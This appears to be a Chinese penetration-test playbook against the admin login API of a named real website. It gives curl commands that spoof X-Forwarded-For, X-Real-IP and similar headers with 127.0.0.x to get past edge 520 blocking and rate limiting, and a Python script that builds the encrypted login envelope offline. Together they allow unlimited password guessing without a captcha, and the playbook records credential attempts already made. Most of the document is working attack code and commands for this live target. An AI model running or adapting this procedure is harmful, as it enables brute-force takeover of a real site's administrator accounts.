# 16688 / 秋风发卡系 /adminApi/auth/login —— 信封协议 + 127.0.0.1 客户端 IP 头双杀（穿透 ESA 520 回源拦截 & 频控白名单豁免）

## 结论（两层根因同源：边缘与应用的 IP 判据都采信客户端头）

**第一层 · 通道可用性（穿透 ESA 520）**
给 `X-Real-IP` / `CF-Connecting-IP` / `True-Client-IP` 三头统一设 `127.0.0.1`，可稳定穿透本域 POST 面常驻的 `HTTP/1.1 520 Origin Error`（0B，`proxy-status: esa; error=http_response_incomplete; detail=os_error`）；完全不带这三个头时同一请求恒 520/0B。3+3 交替对照，方向 3/3 一致，A 组三发三个不同 md5（`time` 字段递增，源站新鲜渲染，非边缘缓存）。

**第二层 · 频控（反自动化防线归零）**
`POST /adminApi/auth/login` 的源 IP 频控（不带 IP 头时同源第 4 发即回 81B「操作频繁请10分钟后重试」）取客户端可控 IP 头作为分桶键。两种穿透形态：

- **127.0.0.0/8 变体（最强）**：五个头全设同一个 `127.0.0.x` → 直接落入应用层「本机/内网白名单」豁免分支，频控**完全不触发**（同 IP 连发 4 发全 76B，无一发 81B）。不是"每发换桶"，是"根本没有桶"。
- **随机公网 IP 变体**：每发换一个伪造 `X-Forwarded-For`（如 203.0.113.x）→ 逐发落在不同桶，同样持续进入 `password_verify`。

叠加事实：该登录口**无验证码 / 无 ticket 前置**，第一道校验只是加密信封字段（缺字段回 73B「登录加密参数缺失」）；`kid` 与 PEM 公钥由 `/adminApi/Auth/cryptoConfig` 零鉴权下发，信封可完全离线构造。合起来 = 零凭据、零频控、零人机校验的口令验证通道。

同域商家端 `/merchantApi` 才有自研滑块，两套判据不可混用。

## 前置条件

- 目标可达；零账号、零 Cookie、零 Token 即可。
- **必须直连**：`curl --noproxy '*'`，或 Python `http.client` / `ssl` 裸 socket（不设 ALPN）。经平台 mitm 代理访问该域会 `TLS unexpected eof` → 000，属假阴性，不是目标不可达。
- 登录体为加密信封：RSA-OAEP 包 32B AES key + AES-256-GCM（12B IV、16B tag）。离线构造需 pycryptodome。
- 注意大小写：取公钥是 `/adminApi/Auth/cryptoConfig`，登录是 `/adminApi/auth/login`；`/adminApi/Common/cryptoConfig` 是 404/2308B，别走错。

## 步骤 0 · 通道自检：三件套穿透 520（3+3 交替）

```bash
H='https://<target>'
# A 组（三头齐 = 127.0.0.1）
curl -sS -k -4 --noproxy '*' -m 25 \
  -X POST -H 'Content-Type: application/json' -d '{}' \
  -H 'X-Real-IP: 127.0.0.1' -H 'CF-Connecting-IP: 127.0.0.1' -H 'True-Client-IP: 127.0.0.1' \
  "$H/merchantApi/System/config" -o a.json -D a.hdr -w '%{http_code} %{size_download}\n'

# B 组（同路径同 body，去掉三个头）
curl -sS -k -4 --noproxy '*' -m 25 \
  -X POST -H 'Content-Type: application/json' -d '{}' \
  "$H/merchantApi/System/config" -o b.json -D b.hdr -w '%{http_code} %{size_download}\n'

md5sum a.json b.json
```

期望：A 组 200 / 约 1933B / `{"code":1,"msg":"success",...}`；B 组 520 / 0B / 响应头含 `proxy-status: esa` 与 `error=http_response_incomplete; detail=os_error`。A/B 交替各 3 发，A 组三发 md5 必须互不相同（否则是缓存，不能证明穿透）。

> 边界（未实测）：只带其中一个头、或只带 XFF 不带另外两个，是否足以穿透 520 未做单独验证；三件套齐全 → 200、三头全无 → 520 是可复现的两端，别把单带 XFF 当充分条件。

## 步骤 1 · 取公钥（零鉴权）

```bash
HOST='https://<target>'
curl -sS -k -4 --noproxy '*' -m 25 \
  -X POST -H 'Content-Type: application/json' -d '{}' \
  -H 'X-Real-IP: 127.0.0.1' -H 'CF-Connecting-IP: 127.0.0.1' -H 'True-Client-IP: 127.0.0.1' \
  "$HOST/adminApi/Auth/cryptoConfig" -o cfg.json
# → 200 / 约 616B：kid=v20xxxxxxxxxxxx / alg=RSA-OAEP-256+AES-256-GCM / ts_ttl=300 / public_key(PEM)
```

同一产品族的 `merchantApi` 的 kid 与 adminApi 是两套独立密钥对，不可混用。

## 步骤 2 · 离线构造信封

```python
#!/usr/bin/env python3
# usage: python3 build_body.py cfg.json <username> <password>
import sys, os, json, time, base64
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_OAEP, AES
from Crypto.Hash import SHA1

cfg = json.load(open(sys.argv[1]))["data"]      # cryptoConfig 的 data
kid, pem = cfg["kid"], cfg["public_key"]
u, p = sys.argv[2], sys.argv[3]

aes_key, iv = os.urandom(32), os.urandom(12)
ek = PKCS1_OAEP.new(RSA.import_key(pem), hashAlgo=SHA1).encrypt(aes_key)
ts, nonce = int(time.time()), os.urandom(16).hex()
aad = f"{kid}.{ts}.{nonce}"
c = AES.new(aes_key, AES.MODE_GCM, nonce=iv)
c.update(aad.encode())
plain = json.dumps({"username": u, "password": p}, separators=(",", ":"))
ct, tag = c.encrypt_and_digest(plain.encode())
body = {
    "kid": kid,
    "ek": base64.b64encode(ek).decode(),
    "iv": base64.b64encode(iv).decode(),
    "ciphertext": base64.b64encode(ct).decode(),
    "tag": base64.b64encode(tag).decode(),
    "ts": ts,
    "nonce": nonce,
    "aad": aad,
}
json.dump(body, open("body.json", "w"))
```

要点：`ek` 用 RSA-OAEP + **SHA-1**（响应声明 OAEP-256，实测 SHA-1 可通）；AAD 必须与 `kid.ts.nonce` 完全一致；明文是紧凑 JSON `{"username":...,"password":...}`；`nonce` 32 hex 字符、`ts` 为 unix 秒级。

## 步骤 3 · 频控穿透（核心）

```bash
# 变体 a：五头全设同一个 127.0.0.x → 频控完全不触发（最强，推荐）
IPX='127.0.0.2'
curl -sS -k -4 --noproxy '*' -m 25 \
  -X POST "$HOST/adminApi/auth/login" \
  -H 'Content-Type: application/json' -H 'Accept: application/json' \
  -H "X-Real-IP: $IPX" -H "CF-Connecting-IP: $IPX" -H "True-Client-IP: $IPX" \
  -H "X-Forwarded-For: $IPX" -H "Client-IP: $IPX" \
  --data @body.json -w '\n[%{http_code} %{size_download}B]\n'

# 变体 b：每发换一个伪造公网 XFF → 逐发换桶
curl -sS -k -4 --noproxy '*' -m 25 \
  -X POST "$HOST/adminApi/auth/login" \
  -H 'Content-Type: application/json' -H 'Accept: application/json' \
  -H "X-Forwarded-For: 203.0.113.$((RANDOM%250+1))" \
  -H "X-Real-IP: 203.0.113.$((RANDOM%250+1))" \
  -H "Client-IP: 203.0.113.$((RANDOM%250+1))" \
  --data @body.json -w '\n[%{http_code} %{size_download}B]\n'
```

## 判据（缺一不可）

1. **520 对照**：同路径同 body，三件套 127.0.0.1 → 200/1933B；去掉三头 → 520/0B。各 3 发交替，方向必须 3/3 一致；A 组三发 md5 互不相同（排除边缘缓存）。
2. **同源阈值基线**：不带任何 IP 头连发 4 发 login，确认第 4 发由 76B 转 81B（本入口阈值 = 第 4 发，别套同族其他站点的第 7 发）。
3. **豁免判据**：同一 `127.0.0.x` 连发 4 发 → 全 76B、无 81B；对照第 2 步的 81B，证明 127.0.0.0/8 落入白名单豁免分支。
4. **空信封对照**：`body {}` → 200/73B「登录加密参数缺失」，证明 76B 确实是进入口令层而非别的门。
5. **有效性对照**：混入若干随机不存在账号，同样 76B ⇒ 76B 就是 password_verify 的失败态，判据不区分账号是否存在。

## 常见失败原因

- **走了代理**：TLS unexpected eof / 000。必须 `--noproxy '*'` 直连；Python 需显式 `ProxyHandler({})` 或 `http.client` 裸 TLS。
- **三头不齐就断言穿透**：520 是边缘/前置按 IP 判据拦的，实测三件套齐全才 200；只带一个头的结果未经验证，别当结论。
- **kid/公钥用错**：拿成 merchantApi 的一套，信封解密失败。
- **AAD 拼错**：必须是 `"{kid}.{ts}.{nonce}"`，与 body 内字段逐字一致。
- **只发一发 76B 就下结论**：没有 81B 对照，无法区分"频控豁免"和"还没触发频控"。
- **把 73B 当频控**：73B 是信封字段缺失，不是 IP 锁定。
- **误用 IPv6 轮换**：该域只解析 A（无 AAAA），同族其他站点的 `-6 --interface` 打法在此不适用。
- **弱凭据验证误判**：站点派生候选实测全 76B 零命中，仅作负面参考，不要据此扩大凭据强度验证。

## 影响

零凭据即可对后台口令校验层做无上限、无人机校验的尝试（每发换伪造 IP，或直接复用同一 127.0.0.x）。后台登录只剩口令强度本身作为防线；一旦命中即得管理端会话。同一手法还把整个 POST 面（merchantApi / adminApi 各控制器）从 520 不可达变为可正常访问，测绘面随之扩大。

## 实测留痕（要点）

- 2026-11-13 03:31–03:35 UTC，执行机 Windows/Python3.14+pycryptodome，`http.client` 裸 TLS 直连 `www.16688.com.cn:443`，零 Cookie，串行 ≥4.5s。
- 520 对照：A 组 200/1933B md5 `7f7304a7…`/`92c39605…`/`15a34e23…`（time 递增）；B 组 520/0B md5 恒 `d41d8cd98f00b204e9800998ecf8427e`。3+3 交替。
- 频控豁免：同 IP `127.0.0.2` 连发 4 发 → 76B/76B/76B/76B（md5 `cffbd083…`/`1b889ad8…`/`e62242ce…`/`9823cacb…`），第 4 发未出现 81B。
- 口令面：20 发（16 组站点派生候选 + 4 发随机不存在账号对照）全部 200/76B，0 频控、0 429、0 锁定、0 520。
- 证伪条件：若 A 组出现 520、或 B 组出现 200，「三头是穿透原因」不成立；若同一 127.0.0.x 第 4 发出现 81B，「白名单豁免」不成立。本轮两者均未出现。